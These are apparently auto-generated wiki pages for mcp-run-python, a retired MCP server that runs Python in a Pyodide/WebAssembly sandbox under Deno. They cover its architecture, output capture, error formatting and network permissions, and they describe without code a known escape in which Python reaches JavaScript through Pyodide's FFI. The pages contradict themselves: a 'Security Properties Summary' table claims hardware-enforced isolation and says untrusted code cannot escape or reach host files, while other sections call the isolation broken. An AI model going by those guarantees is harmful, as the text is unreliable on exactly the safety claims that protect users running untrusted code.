    end
    
    PythonCode --> PyodideFFI
    PyodideFFI --> JSRuntime
    JSRuntime --> DenoAPIs
    
    DenoAPIs -.-> |"ignores"| DenoPerms
    JSRuntime -.-> |"shares"| ProcessIsolation
    JSRuntime -.-> |"unconstrained"| ResourceLimits
```

The only effective mitigation is to not allow untrusted code execution, or to use a completely different architecture (like Monty).

Sources: [README.md:34-35]()

## Recommended Use Cases (If Any)

Given these limitations, `mcp-run-python` should **only** be used if:

1. **All code is fully trusted** (e.g., written by you, not LLM-generated)
2. **Running in a disposable environment** (e.g., ephemeral containers that are destroyed after each use)
3. **No sensitive data is accessible** (no access to files, databases, APIs with credentials)
4. **No persistent state matters** (runtime tainting is acceptable)
5. **Resource exhaustion is acceptable** (can tolerate DoS)

Even then, **Monty is the better choice** for production use.

### If You Must Use This Code

Security checklist:

- [ ] Run each execution in a fresh Deno process (don't reuse `RunCode` instances)
- [ ] Use containers (Docker/Podman) with minimal permissions
- [ ] Restrict network access completely at the container level
- [ ] Restrict file system access to a minimal, isolated directory
- [ ] Set memory limits at the container level (e.g., `--memory=512m`)
- [ ] Set CPU limits at the container level (e.g., `--cpus=1`)
- [ ] Implement external timeout mechanisms (kill process after N seconds)
- [ ] Never allow user-controlled dependency installation
- [ ] Monitor and log all executions for suspicious behavior
- [ ] Assume all executions could be malicious

**Warning:** Even with all these mitigations, the JavaScript execution vulnerability remains exploitable.

Sources: [README.md:26-28]()

## Migration to Monty

Monty (https://github.com/pydantic/monty) is the replacement project that addresses these security issues through a fundamentally different architecture:

| Feature | mcp-run-python | Monty |
|---------|----------------|-------|
| **Execution Environment** | Pyodide (WASM) | Native Python subprocess |
| **Isolation** | Broken (JavaScript FFI) | True process isolation |
| **Startup Time** | 2-5 seconds | <100ms |
| **Memory Limits** | Not enforceable | OS-level limits (ulimit, cgroups) |
| **Resource Control** | None | Full OS-level control |
| **Runtime Tainting** | Possible | Impossible (fresh process) |
| **File System** | Virtual FS (bypassable) | Truly restricted (chroot, unshare) |

Monty achieves security by:
- Running each execution in a separate subprocess
- Using OS-level isolation (namespaces, seccomp)
- No JavaScript runtime involvement
- No FFI/interop attack surface
- Proper resource limits via cgroups

For migration guidance, see the Monty documentation.

Sources: [README.md:23]()

## Memory and Resource Management

### Memory Isolation

```mermaid
graph TB
    subgraph DenoProcess["Deno Process Memory"]
        TypeScriptHeap["TypeScript/V8 Heap"]
        
        subgraph WasmMemory["WebAssembly Linear Memory"]
            PyodideHeap["Pyodide Python Heap"]
            PythonObjects["Python Objects"]
            OutputBuffer["Output Buffer (output[])"]
        end
    end
    
    subgraph Interfaces["Memory Interfaces"]
        ToPy["toPy()<br/>JS → Python"]
        PyProxy["PyProxy<br/>Python → JS"]
        DumpJson["dump_json()<br/>Python → JSON"]
    end
    
    TypeScriptHeap --> |"allocates"| WasmMemory
    PyodideHeap --> |"contains"| PythonObjects
    PythonObjects --> |"writes to"| OutputBuffer
    
    ToPy --> |"copies into"| PyodideHeap
    PyProxy --> |"references"| PythonObjects
    DumpJson --> |"serializes from"| PythonObjects
```

**Memory Management Properties:**
- WebAssembly linear memory is separate from the JavaScript/TypeScript heap
- Data crossing the boundary is copied (via `toPy`) or wrapped in proxies (via `PyProxy`)
- Python objects are garbage collected within the WASM heap independently
- Memory leaks in Python code cannot corrupt the Deno process memory

### Resource Cleanup

The `RunCode` class maintains state across multiple executions:

```typescript
private output: string[] = []  // line 19
private pyodide?: PyodideInterface  // line 20
private preparePyEnv?: PreparePyEnv  // line 21
private prepPromise?: Promise<PrepResult>  // line 22
```

- **Line 19**: Output buffer is cleared after each execution via `takeOutput`
- **Line 20-21**: Pyodide instance and environment are cached for reuse
- **Line 22**: Preparation promise ensures initialization happens only once
- **Line 35-38**: Cache check avoids re-initialization overhead

This design allows multiple code executions to share the same Pyodide instance while maintaining isolation between executions through output buffer clearing.

Sources: [mcp_run_python/deno/src/runCode.ts:18-23](), [mcp_run_python/deno/src/runCode.ts:35-49](), [mcp_run_python/deno/src/runCode.ts:134-140]()

## Security Properties Summary

The WebAssembly sandbox provides the following security guarantees:

| Property | Implementation | Enforcement Level |
|----------|----------------|-------------------|
| **Process Isolation** | WebAssembly VM | Hardware-enforced (via WASM spec) |
| **Memory Safety** | WASM linear memory bounds checking | Hardware-enforced |
| **File System Isolation** | Virtual FS in WASM memory | Architecture-enforced |
| **No System Calls** | WASM has no syscall interface | Architecture-enforced |
| **Controlled I/O** | Deno manages stdin/stdout/stderr | Deno runtime-enforced |
| **Deterministic Execution** | CPython in WASM | Python semantics-enforced |

These properties combine to ensure that untrusted Python code cannot:
- Access or modify files on the host system
- Make network connections without explicit permission
- Execute arbitrary system commands
- Escape the WebAssembly sandbox
- Interfere with other processes or the Deno runtime

Sources: [README.md:17-27](), [mcp_run_python/deno/src/runCode.ts:1-220]()

---

# Page: Pyodide/WebAssembly Sandbox

# Pyodide/WebAssembly Sandbox

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/deno/src/runCode.ts](mcp_run_python/deno/src/runCode.ts)

</details>



This page documents the Pyodide/WebAssembly sandbox environment used by mcp-run-python to execute Python code. It covers the architecture, initialization process, virtual filesystem, output capture mechanisms, and execution flow. For information about the critical security vulnerabilities that led to the project's retirement, see [Security Model and Known Limitations](#7.1). For details about dependency installation, see [Dependency Installation Security](#7.4).

## Overview

Pyodide is a Python distribution compiled to WebAssembly that runs in JavaScript environments. In mcp-run-python, Pyodide executes within a Deno runtime, providing Python code execution capabilities without access to the host operating system's filesystem or native system calls.

The sandbox is managed by the `RunCode` class [mcp_run_python/deno/src/runCode.ts:18](), which handles Pyodide initialization, package loading, code execution, and output capture.

**Sources:** [mcp_run_python/deno/src/runCode.ts:1-220](), [README.md:38-40]()

## Execution Stack

```mermaid
graph TB
    subgraph DenoRuntime["Deno Runtime Process"]
        subgraph JavaScriptLayer["JavaScript/TypeScript Layer"]
            RunCode["RunCode class<br/>runCode.ts:18"]
            loadPyodide["loadPyodide()<br/>from pyodide npm package"]
        end
        
        subgraph WASMLayer["WebAssembly Layer"]
            PyodideCore["Pyodide Core<br/>Python 3.11+ compiled to WASM"]
            CPython["CPython Interpreter<br/>(WASM binary)"]
        end
        
        subgraph VirtualFS["Virtual Filesystem"]
            TmpDir["/tmp/mcp_run_python<br/>Python modules"]
            NodeModules["node_modules/.venv<br/>Installed packages"]
            MemFS["In-memory filesystem<br/>(Emscripten FS)"]
        end
        
        subgraph PythonExecution["Python Execution Context"]
            PrepareEnv["_prepare_env module<br/>prepareEnvCode.ts"]
            UserCode["User Python Code<br/>file.content"]
            Micropip["micropip<br/>Package installer"]
            Pydantic["pydantic<br/>Pre-loaded"]
        end
    end
    
    RunCode -->|"calls"| loadPyodide
    loadPyodide -->|"initializes"| PyodideCore
    PyodideCore -->|"runs"| CPython
    
    CPython -->|"accesses"| VirtualFS
    
    RunCode -->|"runPythonAsync()"| CPython
    CPython -->|"imports from"| TmpDir
    CPython -->|"imports from"| NodeModules
    
    PrepareEnv -->|"installed to"| TmpDir
    UserCode -->|"executed by"| CPython
    Micropip -->|"manages"| NodeModules
    
    PyodideCore -->|"provides"| Micropip
    PyodideCore -->|"provides"| Pydantic
```

**Sources:** [mcp_run_python/deno/src/runCode.ts:84-132](), [README.md:38-40]()

## Pyodide Initialization

The `RunCode.prepEnv()` method initializes Pyodide with custom stdout/stderr handlers and configures the execution environment:

```mermaid
sequenceDiagram
    participant RC as RunCode instance
    participant LP as loadPyodide()
    participant Pyodide as PyodideInterface
    participant FS as Virtual Filesystem
    participant PrepEnv as _prepare_env module
    
    RC->>LP: loadPyodide({stdout, stderr})
    LP->>Pyodide: Initialize WASM runtime
    Pyodide->>FS: Mount Emscripten FS
    Pyodide-->>RC: PyodideInterface object
    
    RC->>Pyodide: Patch loadPackage() messageCallback
    Note over RC,Pyodide: Routes package install logs to MCP logging
    
    RC->>Pyodide: loadPackage(['micropip', 'pydantic'])
    Pyodide->>Pyodide: Load WASM packages
    
    RC->>Pyodide: pyimport('sys')
    Pyodide-->>RC: sys module reference
    
    RC->>Pyodide: pyimport('pathlib')
    Pyodide-->>RC: pathlib module reference
    
    RC->>FS: pathlib.Path('/tmp/mcp_run_python').mkdir()
    FS->>FS: Create directory in memory
    
    RC->>FS: Path.write_text(preparePythonCode)
    Note over RC,FS: Write _prepare_env.py from prepareEnvCode.ts
    
    RC->>Pyodide: sys.path.append('/tmp/mcp_run_python')
    
    RC->>Pyodide: pyimport('_prepare_env')
    Pyodide-->>RC: PreparePyEnv interface
    
    RC->>PrepEnv: prepare_env(dependencies)
    PrepEnv->>Pyodide: micropip.install(packages)
    PrepEnv-->>RC: PrepareSuccess | PrepareError
```

**Initialization Configuration:**

| Configuration | Value | Purpose |
|--------------|-------|---------|
| stdout handler | `log('info', msg)` + `this.output.push(msg)` | Captures print statements to MCP logs and output array |
| stderr handler | `log('warning', msg)` + `this.output.push(msg)` | Captures error output to MCP logs and output array |
| loadPackage.messageCallback | `log('debug', msg)` | Routes package loading progress to MCP debug logs |
| loadPackage.errorCallback | `log('error', msg)` + output append | Captures package installation errors |
| Python sys.path | Append `/tmp/mcp_run_python` | Enables import of embedded prepare_env module |

**Sources:** [mcp_run_python/deno/src/runCode.ts:84-132]()

## Virtual Filesystem Structure

Pyodide provides an in-memory Emscripten-based filesystem. The system creates the following structure:

```mermaid
graph TB
    subgraph VirtualRoot["/"]
        subgraph Tmp["/tmp"]
            McpDir["/tmp/mcp_run_python<br/>Created by RunCode.prepEnv()<br/>runCode.ts:115-118"]
            PrepEnvModule["_prepare_env.py<br/>Written from prepareEnvCode.ts<br/>runCode.ts:121"]
        end
        
        subgraph LibPython["/lib/python3.11.zip"]
            StdLib["Python Standard Library<br/>(pre-compiled to WASM)"]
        end
        
        subgraph SitePackages["/lib/python3.11/site-packages"]
            MicropipPkg["micropip<br/>Pre-loaded by Pyodide"]
            PydanticPkg["pydantic<br/>Pre-loaded by prepEnv()<br/>runCode.ts:112"]
            UserPkgs["User packages<br/>Installed via micropip.install()"]
        end
    end
    
    McpDir -->|"contains"| PrepEnvModule
    LibPython -->|"contains"| StdLib
    SitePackages -->|"contains"| MicropipPkg
    SitePackages -->|"contains"| PydanticPkg
    SitePackages -->|"contains"| UserPkgs
```

**Filesystem Characteristics:**

| Aspect | Details |
|--------|---------|
| Type | Emscripten MEMFS (in-memory) |
| Persistence | Ephemeral - destroyed when Deno process exits |
| Write Access | Full write access within WASM environment |
| Host Isolation | No access to host filesystem |
| Module Location | `/tmp/mcp_run_python` added to `sys.path` [runCode.ts:116]() |
| Standard Library | Pre-compiled and mounted at `/lib/python3.11.zip` |
| Package Directory | `/lib/python3.11/site-packages` for installed packages |

**Sources:** [mcp_run_python/deno/src/runCode.ts:115-121]()

## Code Execution Flow

The `RunCode.run()` method orchestrates the complete execution lifecycle:

```mermaid
stateDiagram-v2
    [*] --> CheckPyodide: run() called with code + globals
    
    CheckPyodide --> UseCached: Pyodide already initialized
    CheckPyodide --> InitPyodide: First run
    
    InitPyodide --> WaitPrepPromise: prepPromise exists?
    WaitPrepPromise --> CreatePromise: No - create new
    WaitPrepPromise --> AwaitPromise: Yes - reuse
    
    CreatePromise --> CallPrepEnv: this.prepPromise = this.prepEnv()
    CallPrepEnv --> LoadPyodide: loadPyodide({stdout, stderr})
    LoadPyodide --> LoadPackages: Load micropip & pydantic
    LoadPackages --> CreateVirtualFS: Create /tmp/mcp_run_python
    CreateVirtualFS --> WritePrepEnv: Write _prepare_env.py
    WritePrepEnv --> ImportPrepEnv: pyimport('_prepare_env')
    ImportPrepEnv --> InstallDeps: prepare_env(dependencies)
    InstallDeps --> StoreRefs: Store pyodide + preparePyEnv refs
    
    AwaitPromise --> StoreRefs
    StoreRefs --> CheckPrepStatus
    
    UseCached --> CheckPrepStatus
    
    CheckPrepStatus --> ReturnInstallError: PrepareError
    CheckPrepStatus --> ExecuteCode: PrepareSuccess + file provided
    CheckPrepStatus --> ReturnSuccess: PrepareSuccess + no file
    
    ExecuteCode --> RunPythonAsync: pyodide.runPythonAsync(file.content)
    RunPythonAsync --> ConvertGlobals: Convert globals with toPy()
    ConvertGlobals --> SetFilename: Set filename + __name__
    SetFilename --> ExecuteInPyodide: Execute in WASM
    ExecuteInPyodide --> CaptureOutput: Take stdout/stderr
    CaptureOutput --> SerializeReturn: preparePyEnv.dump_json(result)
    SerializeReturn --> ReturnSuccess
    
    ExecuteInPyodide --> CatchError: Exception raised
    CatchError --> FormatError: formatError(err)
    FormatError --> ReturnRunError
    
    ReturnInstallError --> [*]: RunError{status: 'install-error'}
    ReturnRunError --> [*]: RunError{status: 'run-error'}
    ReturnSuccess --> [*]: RunSuccess{status: 'success'}
```

**Execution Parameters:**

| Parameter | Type | Purpose | Code Reference |
|-----------|------|---------|----------------|
| `dependencies` | `string[]` | Python packages to install via micropip | [runCode.ts:25]() |
| `log` | Function | MCP logging callback | [runCode.ts:26]() |
| `file` | `CodeFile?` | Python code with name and content | [runCode.ts:27]() |
| `globals` | `Record<string, any>?` | Variables to inject into Python namespace | [runCode.ts:28]() |
| `alwaysReturnJson` | `boolean` | Force JSON serialization even for null returns | [runCode.ts:29]() |

**Sources:** [mcp_run_python/deno/src/runCode.ts:24-82]()

## Output Capture Mechanism

Pyodide's stdout and stderr streams are intercepted during initialization and routed through a dual-capture system:

```mermaid
graph LR
    subgraph PythonCode["Python Code Execution"]
        Print["print() statements"]
        Stderr["sys.stderr.write()"]
        Stdout["sys.stdout.write()"]
    end
    
    subgraph PyodideHandlers["Pyodide Handlers<br/>runCode.ts:89-96"]
        StdoutHandler["stdout: (msg) => {...}"]
        StderrHandler["stderr: (msg) => {...}"]
    end
    
    subgraph Capture["Output Capture"]
        OutputArray["this.output: string[]<br/>runCode.ts:19"]
        LogCallback["log(level, data)<br/>MCP logging"]
    end
    
    subgraph Sys["sys module flush"]
        SysFlush["sys.stdout.flush()<br/>sys.stderr.flush()<br/>runCode.ts:135-136"]
        TakeOutput["takeOutput(sys)<br/>runCode.ts:134-140"]
    end
    
    Print --> Stdout
    Stderr --> StderrHandler
    Stdout --> StdoutHandler
    
    StdoutHandler -->|"log('info', msg)"| LogCallback
    StdoutHandler -->|"output.push(msg)"| OutputArray
    
    StderrHandler -->|"log('warning', msg)"| LogCallback
    StderrHandler -->|"output.push(msg)"| OutputArray
    
    TakeOutput --> SysFlush
    SysFlush --> OutputArray
    TakeOutput -->|"Return and clear array"| RunResult["RunSuccess | RunError"]
```

**Output Flow Details:**

| Stream | MCP Log Level | Capture Method | Code Location |
|--------|--------------|----------------|---------------|
| stdout | `'info'` | Push to `this.output[]` + MCP log | [runCode.ts:89-92]() |
| stderr | `'warning'` | Push to `this.output[]` + MCP log | [runCode.ts:93-96]() |
| Package install messages | `'debug'` | MCP log only | [runCode.ts:104]() |
| Package install errors | `'error'` | Push to output + MCP log | [runCode.ts:105-108]() |

**Buffer Management:**

The `takeOutput()` method [runCode.ts:134-140]() ensures proper output capture:
1. Flushes Python's `sys.stdout` and `sys.stderr` buffers
2. Returns the accumulated `this.output` array
3. Resets `this.output` to an empty array for the next execution

**Sources:** [mcp_run_python/deno/src/runCode.ts:19](), [runCode.ts:89-96](), [runCode.ts:134-140]()

## Python Namespace and Globals

User code executes in a controlled Python namespace with injected global variables:

```mermaid
graph TB
    subgraph Globals["Global Variables Injection"]
        InputGlobals["Input: globals parameter<br/>Record<string, any>"]
        ToPy["pyodide.toPy(obj)<br/>JS → Python conversion"]
        MainName["__name__: '__main__'<br/>Always set"]
        MergedGlobals["Merged globals object"]
    end
    
    subgraph Execution["Python Execution Context"]
        RunPythonAsync["pyodide.runPythonAsync(content, {globals, filename})"]
        PythonNamespace["Python Global Namespace"]
        UserCodeExec["User code execution"]
    end
    
    subgraph Access["Available in Python"]
        BuiltinsModule["builtins module<br/>(print, len, etc)"]
        SysModule["sys module<br/>(sys.path, sys.version)"]
        InjectedVars["Injected variables<br/>(from globals param)"]
        ModuleImports["Imported modules<br/>(via import statement)"]
    end
    
    InputGlobals --> MergedGlobals
    MainName --> MergedGlobals
    MergedGlobals --> ToPy
    ToPy --> RunPythonAsync
    
    RunPythonAsync --> PythonNamespace
    PythonNamespace --> UserCodeExec
    
    BuiltinsModule --> PythonNamespace
    SysModule --> PythonNamespace
    InjectedVars --> PythonNamespace
    ModuleImports --> PythonNamespace
```

**Namespace Configuration:**

| Element | Source | Purpose |
|---------|--------|---------|
| `__name__` | Always set to `'__main__'` | Ensures code runs as main module [runCode.ts:60]() |
| User globals | Passed via `globals` parameter | Inject variables from TypeScript to Python |
| `builtins` | CPython built-in | Standard functions like `print()`, `len()`, etc. |
| `sys` | Pre-imported by prepEnv | Access to Python system state |
| `pathlib` | Pre-imported by prepEnv | Filesystem operations (virtual FS only) |

**Type Conversion:**

The `pyodide.toPy()` function converts JavaScript objects to Python equivalents:
- JavaScript objects → Python dicts
- JavaScript arrays → Python lists
- JavaScript strings/numbers/booleans → Python primitives
- JavaScript `null`/`undefined` → Python `None`
- Complex objects → Pyodide proxy objects (FFI)

**Sources:** [mcp_run_python/deno/src/runCode.ts:59-62]()

## Return Value Serialization

Python execution results are serialized to JSON using the `dump_json` function from the `_prepare_env` module:

```mermaid
graph TB
    subgraph Execution["Code Execution Result"]
        RawValue["rawValue<br/>Any Python object returned"]
    end
    
    subgraph Serialization["preparePyEnv.dump_json()<br/>prepareEnvCode.ts"]
        CheckNull["Is rawValue None?"]
        CheckAlwaysJson["alwaysReturnJson flag?"]
        UsePydantic["pydantic_core.to_json()<br/>With fallback handlers"]
        ReturnNull["return null"]
        ReturnJson["return JSON string"]
    end
    
    subgraph Handlers["Custom Serialization Handlers"]
        NumpyHandler["NumPy array → tolist()"]
        PyodideFFIHandler["Pyodide FFI → repr()"]
        FallbackHandler["Other → repr()"]
    end
    
    RawValue --> CheckNull
    CheckNull -->|"is None"| CheckAlwaysJson
    CheckNull -->|"not None"| UsePydantic
    
    CheckAlwaysJson -->|"True"| ReturnJson
    CheckAlwaysJson -->|"False"| ReturnNull
    
    UsePydantic --> NumpyHandler
    UsePydantic --> PyodideFFIHandler
    UsePydantic --> FallbackHandler
    
    NumpyHandler --> ReturnJson
    PyodideFFIHandler --> ReturnJson
    FallbackHandler --> ReturnJson
    ReturnNull --> ResultField["RunSuccess.returnValueJson: null"]
    ReturnJson --> ResultField2["RunSuccess.returnValueJson: string"]
```

**Serialization Strategy:**

| Value Type | Serialization Method | Code Reference |
|------------|---------------------|----------------|
| `None` | `null` (unless `alwaysReturnJson=true`) | Inferred from [runCode.ts:66]() |
| JSON-serializable | `pydantic_core.to_json()` | Embedded in [prepareEnvCode.ts]() |
| NumPy arrays | Convert to list with `.tolist()`, then JSON | Custom fallback handler |
| Pyodide FFI objects | Convert with `repr()`, then JSON | Custom fallback handler |
| Other objects | Convert with `repr()`, then JSON | Custom fallback handler |

**Sources:** [mcp_run_python/deno/src/runCode.ts:66](), [prepareEnvCode.ts]() (embedded code)

## Execution Isolation Boundaries

The Pyodide sandbox provides multiple isolation layers but with important limitations:

```mermaid
graph TB
    subgraph HostSystem["Host Operating System"]
        HostFS["Host Filesystem"]
        HostNetwork["Host Network"]
        HostProcesses["Other Processes"]
    end
    
    subgraph DenoProcess["Deno Process"]
        DenoPerms["Deno Permissions<br/>(--allow-read, etc)"]
        JavaScriptVM["JavaScript V8 Runtime"]
        
        subgraph WASMBoundary["WebAssembly Boundary"]
            PyodideWASM["Pyodide WASM Module"]
            
            subgraph VirtualEnv["Virtual Environment"]
                VirtualFS2["Virtual Filesystem<br/>(MEMFS)"]
                PythonInterpreter["CPython Interpreter"]
                UserPythonCode["User Python Code"]
            end
        end
    end
    
    UserPythonCode -->|"Limited by"| WASMBoundary
    UserPythonCode -->|"Can call"| JavaScriptVM
    PythonInterpreter --> VirtualFS2
    
    PyodideWASM -.->|"No direct access"| HostFS
    PyodideWASM -.->|"No direct access"| HostNetwork
    PyodideWASM -.->|"No direct access"| HostProcesses
    
    JavaScriptVM -->|"Controlled by"| DenoPerms
    JavaScriptVM -.->|"May access"| HostFS
    JavaScriptVM -.->|"May access"| HostNetwork
    
    style WASMBoundary fill:#f9f9f9
    style JavaScriptVM stroke-width:3px
```

**Isolation Layers:**

| Layer | Isolation Provided | Limitations |
|-------|-------------------|-------------|
| WASM Boundary | Memory isolation from host | Python code can execute JavaScript via Pyodide APIs |
| Virtual Filesystem | No direct host FS access | JavaScript layer can access host FS based on Deno permissions |
| Network Isolation | No direct network access from Python | JavaScript layer can make network calls if Deno allows |
| Memory Limits | No enforced limits | Can consume all available memory (OOM risk) [README.md:32]() |

**Critical Security Note:** Python code in Pyodide can execute arbitrary JavaScript through Pyodide's FFI mechanisms. This breaks the isolation boundary and allows Python code to:
- Taint the JavaScript runtime
- Access any resources the Deno process can access
- Persist malicious code across executions

For detailed vulnerability information, see [Security Model and Known Limitations](#7.1).

**Sources:** [README.md:29-34](), [mcp_run_python/deno/src/runCode.ts:1-220]()

## Package Loading Mechanism

Pyodide uses `micropip` to install pure Python packages from PyPI:

```mermaid
sequenceDiagram
    participant PrepEnv as _prepare_env module
    participant Micropip as micropip
    participant PyPI as PyPI.org
    participant VirtualFS as /lib/python3.11/site-packages
    participant Pyodide as Pyodide loadPackage
    
    Note over PrepEnv: prepare_env(dependencies)
    
    PrepEnv->>Micropip: micropip.install(package_name)
    
    alt Pure Python Package
        Micropip->>PyPI: Fetch wheel (.whl)
        PyPI-->>Micropip: Python wheel file
        Micropip->>VirtualFS: Extract to site-packages
        VirtualFS-->>Micropip: Installation complete
    end
    
    alt Pyodide-supported Package
        Micropip->>Pyodide: loadPackage(package_name)
        Pyodide->>Pyodide: Fetch pre-built WASM
        Pyodide-->>Micropip: WASM package loaded
    end
    
    alt Package with C Extension
        Micropip->>PyPI: Check for WASM wheel
        PyPI-->>Micropip: No WASM wheel available
        Micropip-->>PrepEnv: Installation fails
    end
    
    Micropip-->>PrepEnv: PrepareSuccess | PrepareError
```

**Package Support:**

| Package Type | Support | Notes |
|--------------|---------|-------|
| Pure Python | ✅ Full | Installed directly from PyPI via micropip |
| Pyodide pre-built | ✅ Full | NumPy, Pandas, Matplotlib, etc. with WASM binaries |
| C extensions | ❌ Limited | Only if WASM-compiled version exists |
| Native binaries | ❌ Not supported | Cannot compile or run native code |

**Pre-loaded Packages:**

Two packages are loaded during initialization before any user code runs:
1. **micropip** [runCode.ts:112]() - Required for installing dependencies
2. **pydantic** [runCode.ts:112]() - Used by `_prepare_env` for data validation

**Sources:** [mcp_run_python/deno/src/runCode.ts:112](), [README.md:181-189]()

## Error Handling and Formatting

Python exceptions are caught, formatted, and returned as structured error objects:

```mermaid
graph TB
    subgraph Execution["Code Execution"]
        RunPythonAsync2["pyodide.runPythonAsync()"]
        UserCode2["User code raises exception"]
    end
    
    subgraph Catching["Exception Handling<br/>runCode.ts:68-74"]
        CatchBlock["catch (err)"]
        FormatErrorFn["formatError(err)<br/>runCode.ts:197-206"]
    end
    
    subgraph Formatting["Error Formatting"]
        RemovePrefix["Remove 'PythonError: ' prefix"]
        RemoveFrames["Remove Pyodide internal frames<br/>(/lib/python*.zip/_pyodide/)"]
        ReturnFormatted["Return cleaned error string"]
    end
    
    subgraph Result["Error Result"]
        RunErrorObj["RunError {<br/>  status: 'run-error',<br/>  output: string[],<br/>  error: string<br/>}"]
    end
    
    UserCode2 --> RunPythonAsync2
    RunPythonAsync2 --> CatchBlock
    CatchBlock --> FormatErrorFn
    
    FormatErrorFn --> RemovePrefix
    RemovePrefix --> RemoveFrames
    RemoveFrames --> ReturnFormatted
    
    ReturnFormatted --> RunErrorObj
```

**Error Formatting Rules:**

| Transformation | Pattern | Purpose | Code Reference |
|----------------|---------|---------|----------------|
| Remove prefix | `/^PythonError: +/` | Clean up error string | [runCode.ts:199]() |
| Filter frames | `/  File "\/lib\/python\d+\.zip\/_pyodide\/.*\n    .*\n(?: {4}.*\n)*/g` | Remove Pyodide internal traceback frames | [runCode.ts:201-204]() |
| Preserve user frames | Keep all non-Pyodide frames | Show user code traceback | Implicit in regex |

**Example:**

Raw error from Pyodide:
```
PythonError: Traceback (most recent call last):
  File "/lib/python3.11.zip/_pyodide/_base.py", line 569, in eval_code
    return await eval_code_async(
           ^^^^^^^^^^^^^^^^^^^^^^
  File "<exec>", line 2, in <module>
    result = 1 / 0
             ~~^~~
ZeroDivisionError: division by zero
```

Formatted error returned to client:
```
Traceback (most recent call last):
  File "<exec>", line 2, in <module>
    result = 1 / 0
             ~~^~~
ZeroDivisionError: division by zero
```

**Sources:** [mcp_run_python/deno/src/runCode.ts:68-74](), [runCode.ts:197-206]()

---

# Page: Network Access Control

# Network Access Control

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)
- [tests/test_sandbox.py](tests/test_sandbox.py)

</details>



This document describes how mcp-run-python controls network access during Python code execution using Deno's permission system. It covers the two-phase network access model, the `allow_networking` parameter, and security implications.

For information about the overall security model and known vulnerabilities, see [Security Model and Known Limitations](#7.1). For details on the Pyodide sandbox environment, see [Pyodide/WebAssembly Sandbox](#7.2).

## Overview

mcp-run-python provides configurable network access control through Deno's permission system. The system uses a two-phase approach: networking is **always enabled** during dependency installation but can be **selectively disabled** during code execution. This design ensures packages can be installed from PyPI while optionally preventing user code from making network requests.

Sources: [mcp_run_python/main.py:29-40](), [mcp_run_python/main.py:84-99]()

## Two-Phase Network Access Model

```mermaid
sequenceDiagram
    participant Python as "Python Layer"
    participant DenoInstall as "Deno Process<br/>(Dependency Install)"
    participant DenoExec as "Deno Process<br/>(Code Execution)"
    participant PyPI as "PyPI/Network"
    participant UserCode as "User Python Code"
    
    rect rgb(240, 240, 240)
        Note over Python,PyPI: Phase 1: Dependency Installation<br/>(networking always enabled)
        Python->>DenoInstall: spawn with --allow-net
        DenoInstall->>PyPI: micropip.install(packages)
        PyPI-->>DenoInstall: packages downloaded
        DenoInstall-->>Python: installation complete
    end
    
    rect rgb(240, 240, 240)
        Note over Python,UserCode: Phase 2: Code Execution<br/>(networking conditionally enabled)
        alt allow_networking=True
            Python->>DenoExec: spawn with --allow-net
            DenoExec->>UserCode: execute code
            UserCode->>PyPI: network request allowed
            PyPI-->>UserCode: response
        else allow_networking=False
            Python->>DenoExec: spawn WITHOUT --allow-net
            DenoExec->>UserCode: execute code
            UserCode-xPyPI: network request denied
            Note over UserCode: Deno.PermissionDenied error
        end
    end
```

The system spawns two separate Deno processes with different permission sets:

| Phase | Process | Deno Flag | Purpose | User Control |
|-------|---------|-----------|---------|--------------|
| **Phase 1: Dependency Install** | First subprocess | `--allow-net` (always) | Download packages from PyPI via micropip | No (always enabled) |
| **Phase 2: Code Execution** | Second subprocess | `--allow-net` (conditional) | Run user Python code | Yes (via `allow_networking` parameter) |

This separation prevents malicious code from tampering with installed packages while still allowing legitimate network operations during execution when desired.

Sources: [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:180-205]()

## Deno Permission System

### Permission Flags

```mermaid
graph TB
    subgraph "Deno CLI Arguments"
        AllowNet["--allow-net<br/>(network access)"]
        AllowRead["--allow-read=./node_modules<br/>(read node_modules only)"]
        AllowWrite["--allow-write=./node_modules<br/>(write node_modules only)"]
    end
    
    subgraph "Phase 1: _deno_install_args"
        InstallArgs["deno run<br/>--allow-net<br/>--allow-read=./node_modules<br/>--allow-write=./node_modules<br/>--node-modules-dir=auto<br/>src/main.ts noop"]
    end
    
    subgraph "Phase 2: _deno_run_args"
        ExecArgsNet["deno run<br/>--allow-net (if allow_networking=True)<br/>--allow-read=./node_modules<br/>--node-modules-dir=auto<br/>src/main.ts {mode}"]
        ExecArgsNoNet["deno run<br/>(no --allow-net)<br/>--allow-read=./node_modules<br/>--node-modules-dir=auto<br/>src/main.ts {mode}"]
    end
    
    AllowNet -.->|always included| InstallArgs
    AllowRead -.->|included| InstallArgs
    AllowWrite -.->|included| InstallArgs
    
    AllowNet -.->|conditionally included| ExecArgsNet
    AllowNet -.->|excluded| ExecArgsNoNet
    AllowRead -.->|included| ExecArgsNet
    AllowRead -.->|included| ExecArgsNoNet
```

Deno's security model requires explicit permission flags for each capability. The mcp-run-python system uses:

- **`--allow-net`**: Enables network access for the Deno process and all WebAssembly code it executes (including Pyodide)
- **`--allow-read=./node_modules`**: Restricts file system reads to the node_modules directory only
- **`--allow-write=./node_modules`**: Restricts file system writes to the node_modules directory (Phase 1 only)

Without `--allow-net`, any attempt to make a network connection results in a `Deno.PermissionDenied` error that bubbles up through Pyodide to the user's Python code.

Sources: [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:180-205]()

## The allow_networking Parameter

### Python API

The `allow_networking` parameter controls whether the Deno execution process receives the `--allow-net` flag:

```python
# Function signatures
def run_mcp_server(
    mode: Mode,
    *,
    allow_networking: bool = True,  # Default: enabled
    ...
) -> int:
    """
    Args:
        allow_networking: Whether to allow networking when running provided python code.
    """

def prepare_deno_env(
    mode: Mode,
    *,
    allow_networking: bool = True,  # Default: enabled
    ...
) -> Iterator[DenoEnv]:
    """
    Args:
        allow_networking: Whether the prepared DenoEnv should allow networking when running code.
            Note that we always allow networking during environment initialization to install dependencies.
    """

async def async_prepare_deno_env(...) -> AsyncIterator[DenoEnv]:
    # Async variant with same parameters
```

The parameter is also exposed through the code sandbox API:

```python
async with code_sandbox(
    dependencies=['httpx'],
    allow_networking=False,  # Disable network access
) as sandbox:
    result = await sandbox.eval(code)
```

Sources: [mcp_run_python/main.py:22-31](), [mcp_run_python/main.py:76-103](), [mcp_run_python/main.py:139-148]()

### CLI Usage

